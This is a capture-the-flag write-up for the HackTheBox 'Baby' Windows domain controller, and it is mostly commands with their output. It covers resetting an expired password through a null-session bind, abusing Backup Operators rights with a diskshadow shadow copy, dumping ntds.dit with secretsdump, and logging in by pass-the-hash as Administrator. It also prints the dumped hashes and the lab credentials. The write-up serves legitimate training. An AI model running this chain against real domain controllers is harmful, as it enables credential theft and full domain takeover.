---
title: "Baby - Writeup"
linkTitle: "Baby"
weight: 22
featured: true
platform: "HTB"
name: "Baby"
os: "Windows"
difficulty: "Easy"
points: 20
release: "N/A"
ip: "10.129.234.71"
# Drop a real avatar at static/img/htb/baby.png and uncomment:
# avatar: "/img/htb/baby.png"
tags: ["windows", "active-directory", "password-must-change", "null-session-bind", "backup-operators", "sebackupprivilege", "vss-shadow-copy", "ntds-dit", "secretsdump", "domain-admin"]
description: "Easy Windows Active Directory domain controller. A low-privilege account forced to change its expired password gives an initial foothold, and Backup Operators membership with SeBackupPrivilege is enough to shadow-copy and exfiltrate the entire ntds.dit for a full domain credential dump."
---

{{< htb name="Baby" os="Windows" difficulty="Easy" points="20" ip="10.129.234.71" platform="HTB" >}}

## Reconnaissance

```
(root㉿kali)# nmap 10.129.234.71 -sCV -p53,88,135,139,389,445,464,593,636,3268,3269,3389,5985,9389
```
```
PORT     STATE  SERVICE       VERSION
53/tcp   open   domain        Simple DNS Plus
88/tcp   open   kerberos-sec  Microsoft Windows Kerberos
389/tcp  open   ldap          Microsoft Windows Active Directory LDAP (Domain: baby.vl, Site: Default-First-Site-Name)
445/tcp  open   microsoft-ds?
3268/tcp open   ldap          Microsoft Windows Active Directory LDAP (Domain: baby.vl)
3389/tcp open   ms-wbt-server Microsoft Terminal Services
5985/tcp open   http          Microsoft HTTPAPI httpd 2.0
```
```
| ssl-cert: Subject: commonName=BabyDC.baby.vl
| rdp-ntlm-info:
|   NetBIOS_Computer_Name: BABYDC
|   DNS_Domain_Name: baby.vl
|_  Product_Version: 10.0.20348
```

A single Active Directory domain controller, `BabyDC.baby.vl`, running Windows Server 2022, full Kerberos/LDAP/RDP/WinRM stack exposed.

## Enumeration

Domain user enumeration turns up `Caroline.Robinson` with an initial password, but the account is flagged to force a change before it can authenticate normally.

```
(root㉿kali)# nxc smb baby.vl -u Caroline.Robinson -p BabyStart123! -M change-password -o NEWPASS='NewPass@123'
```
```
SMB 10.129.234.71 445 BABYDC [-] baby.vl\Caroline.Robinson:BabyStart123! STATUS_PASSWORD_MUST_CHANGE
```

The change-password module can't push a new password through this path either, since the account genuinely needs its password reset through the proper protocol first.

## Initial Foothold

```
(root㉿kali)# changepasswd.py baby.vl/Caroline.Robinson:'BabyStart123!'@10.129.234.71 -newpass 'NewPass@123'
```
```
[*] Changing the password of baby.vl\Caroline.Robinson
[!] Password is expired or must be changed, trying to bind with a null session.
[*] Connecting to DCE/RPC as null session
[*] Password was changed successfully.
```

Impacket's `changepasswd.py` falls back to an RPC null-session bind specifically for expired/must-change passwords, a path that doesn't require a valid authenticated session at all, and the reset succeeds. The new credentials authenticate cleanly over WinRM.

```
*Evil-WinRM* PS C:\Users\Caroline.Robinson\Desktop> cat user.txt
af1e2a27d551b407ac95f4bcebda3ce1
```

## Privilege Escalation

`Caroline.Robinson` belongs to **Backup Operators** with **SeBackupPrivilege** enabled, enough to read any file on the domain controller regardless of ACLs, including the live Active Directory database itself. Since `ntds.dit` is locked while the DC is running, a Volume Shadow Copy is created first to get a consistent, lockable-free snapshot.

```
(root㉿kali)# cat vss.dsh
```
```
set context persistent nowriters
set metadata C:\windows\temp\vss_meta.cab
add volume C: alias mydrive
create
expose %mydrive% Z:
```

```
(root㉿kali)# unix2dos vss.dsh
```

```
*Evil-WinRM* PS C:\windows\temp> upload /root/OSCP_AD/3_Privilege_Escalation/SeBackupPrivilegeCmdLets.dll
*Evil-WinRM* PS C:\windows\temp> upload /root/OSCP_AD/3_Privilege_Escalation/SeBackupPrivilegeUtils.dll
*Evil-WinRM* PS C:\windows\temp> upload /root/OSCP_AD/3_Privilege_Escalation/vss.dsh
```

```
*Evil-WinRM* PS C:\windows\temp> diskshadow /s C:\windows\temp\vss.dsh
```
```
Number of shadow copies listed: 1
-> expose %mydrive% Z:
The shadow copy was successfully exposed as Z:\.
```

With the shadow copy mounted at `Z:\`, the backup-privilege cmdlets copy `ntds.dit` straight out of it, bypassing the file lock entirely.

```
*Evil-WinRM* PS C:\windows\temp> Copy-FileSeBackupPrivilege z:\Windows\ntds\ntds.dit C:\windows\temp\ntds.dit
*Evil-WinRM* PS C:\windows\temp> reg save HKLM\SYSTEM C:\windows\temp\SYSTEM
```

```
*Evil-WinRM* PS C:\windows\temp> download ntds.dit /tmp/ntds.dit
*Evil-WinRM* PS C:\windows\temp> download SYSTEM /tmp/SYSTEM
```

```
(root㉿kali)# secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL
```
```
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:ee4457ae59f1e3fbd764e33d9cef123d:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:6da4842e8c24b99ad21a92d620893884:::
baby.vl\Caroline.Robinson:1115:aad3b435b51404eeaad3b435b51404ee:5fa67a134024d41bb4ff8bfd7da5e2b5:::
```

The entire domain's NTLM hashes, `krbtgt` included, come out of a single offline `ntds.dit` dump. The Administrator hash authenticates directly as Domain Admin.

```
(root㉿kali)# evil-winrm -u administrator -H ee4457ae59f1e3fbd764e33d9cef123d -i baby.vl
```
```
*Evil-WinRM* PS C:\Users\Administrator\Documents>
```

```
*Evil-WinRM* PS C:\Users\Administrator\Desktop> cat root.txt
5d80b9e527fa1295c193388c659f4202
```

## Lessons learned

- A `STATUS_PASSWORD_MUST_CHANGE` response isn't a dead end, it's confirmation the credentials are correct, just not usable until reset. `changepasswd.py` handles exactly this case by falling back to an RPC null-session bind, which Microsoft's protocol allows specifically for an account in this expired state.
- `Backup Operators` membership combined with `SeBackupPrivilege` is a direct path to full domain compromise on a DC, not just file-level reads. The privilege applies to `ntds.dit` itself, the entire Active Directory database.
- `ntds.dit` is locked by the running DC process, so a direct copy fails. Creating a Volume Shadow Copy with `diskshadow` sidesteps the lock entirely by exposing a frozen, consistent view of the volume to copy from instead.
- Dumping `ntds.dit` offline with `secretsdump.py` recovers every domain account's NTLM hash at once, including `krbtgt`, turning a single backup-privilege foothold into complete domain credential control in one step.
